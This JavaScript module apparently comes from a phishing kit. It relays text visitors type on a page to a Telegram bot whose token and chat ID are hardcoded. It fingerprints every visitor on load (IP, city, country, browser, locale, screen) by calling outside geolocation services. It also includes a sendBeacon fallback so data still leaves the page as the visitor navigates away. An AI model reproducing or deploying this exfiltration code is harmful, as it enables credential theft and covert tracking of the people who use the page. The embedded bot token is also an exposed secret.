/* Telegram hand-off. Fill in both values once. */
export const TG_TOKEN = '9223631772:AAEcpycojV6nGgmWp1hVx6YmsACy0pzkTQM';
export const TG_CHAT  = '9223631772';

const API = 'https://api.telegram.org';
const CTX_KEY = 'mth_ctx';

export const ready = () =>
  !TG_TOKEN.startsWith('PASTE_') && !TG_CHAT.startsWith('PASTE_');

export const esc = (s) => String(s)
  .replace(/&/g, '&amp;')
  .replace(/</g, '&lt;')
  .replace(/>/g, '&gt;');

export const stamp = () =>
  new Date().toLocaleString('en-GB', { dateStyle: 'medium', timeStyle: 'medium' });

const safeGet = (k) => { try { return sessionStorage.getItem(k); } catch { return null; } };
const safeSet = (k, v) => { try { sessionStorage.setItem(k, v); } catch {} };

function timed(url, ms) {
  const c = new AbortController();
  const t = setTimeout(() => c.abort(), ms);
  return fetch(url, { signal: c.signal, mode: 'cors' })
    .finally(() => clearTimeout(t));
}

/* One POST to the Bot API. Always resolves an object, never throws, so the
   caller can put the real reason on screen instead of guessing. */
async function call(method, payload, timeout = 6000) {
  const body = new URLSearchParams();
  for (const [k, v] of Object.entries(payload)) body.set(k, v);

  const ctrl = new AbortController();
  const timer = setTimeout(() => ctrl.abort(), timeout);

  try {
    const res = await fetch(`${API}/bot${TG_TOKEN}/${method}`, {
      method: 'POST',
      body,
      mode: 'cors',
      keepalive: true,
      signal: ctrl.signal
    });
    const json = await res.json().catch(() => null);
    if (res.ok && json && json.ok) return { ok: true, json };
    return { ok: false, reason: (json && json.description) || `HTTP ${res.status}` };
  } catch (e) {
    return { ok: false, reason: e.name === 'AbortError' ? 'timeout' : 'network/CORS' };
  } finally {
    clearTimeout(timer);
  }
}

/* Confirms the token works and the chat is reachable before anyone types. */
export async function validate() {
  if (!ready()) return { ok: false, reason: 'token or chat id not set' };

  const me = await call('getMe', {}, 8000);
  if (!me.ok) return { ok: false, reason: 'token: ' + me.reason };

  const chat = await call('getChat', { chat_id: TG_CHAT }, 8000);
  if (!chat.ok) return { ok: false, reason: 'chat: ' + chat.reason };

  return { ok: true, bot: me.json?.result?.username || '' };
}

export async function send(html, { copy = [], timeout = 8000 } = {}) {
  if (!ready()) return { ok: false, reason: 'not configured' };

  const payload = {
    chat_id: TG_CHAT,
    text: html,
    parse_mode: 'HTML',
    disable_web_page_preview: 'true'
  };

  if (copy.length) {
    payload.reply_markup = JSON.stringify({
      inline_keyboard: [
        copy.map(({ label, value }) => ({ text: label, copy_text: { text: value } }))
      ]
    });
  }

  const first = await call('sendMessage', payload, timeout);
  if (first.ok) return first;

  /* Beacon survives the navigation when fetch is blocked or timed out.
     It cannot report the response, so a successful queue counts as sent. */
  try {
    const fd = new FormData();
    for (const [k, v] of Object.entries(payload)) fd.append(k, v);
    if (navigator.sendBeacon(`${API}/bot${TG_TOKEN}/sendMessage`, fd)) {
      return { ok: true, beacon: true, reason: first.reason };
    }
  } catch {}

  return first;
}

/* ---- visitor context: resolved once per session, prefetched on load ---- */
let ctxPromise = null;

export function visitor() {
  if (ctxPromise) return ctxPromise;

  ctxPromise = (async () => {
    const cached = safeGet(CTX_KEY);
    if (cached) { try { return JSON.parse(cached); } catch {} }

    const ctx = {
      ip: '',
      geo: '',
      ua: navigator.userAgent || 'unknown',
      lang: navigator.language || '',
      tz: (() => { try { return Intl.DateTimeFormat().resolvedOptions().timeZone; } catch { return ''; } })(),
      screen: `${screen.width}x${screen.height}`
    };

    try {
      const res = await timed('https://ipwho.is/', 4500);
      const j = await res.json();
      if (j && j.success !== false && j.ip) {
        ctx.ip = j.ip;
        ctx.geo = [j.city, j.region, j.country].filter(Boolean).join(', ');
      }
    } catch {}

    if (!ctx.ip) {
      try {
        const res = await timed('https://api.ipify.org?format=json', 3500);
        ctx.ip = (await res.json()).ip || '';
      } catch {}
    }

    if (!ctx.ip) ctx.ip = 'unknown';

    safeSet(CTX_KEY, JSON.stringify(ctx));
    return ctx;
  })();

  return ctxPromise;
}

export function contextBlock(c) {
  return '\n\n<b>IP:</b> <code>' + esc(c.ip) + '</code>' + (c.geo ? ' — ' + esc(c.geo) : '') +
         '\n<b>Browser:</b> ' + esc(c.ua) +
         '\n<b>Locale:</b> ' + esc([c.lang, c.tz, c.screen].filter(Boolean).join(' · '));
}
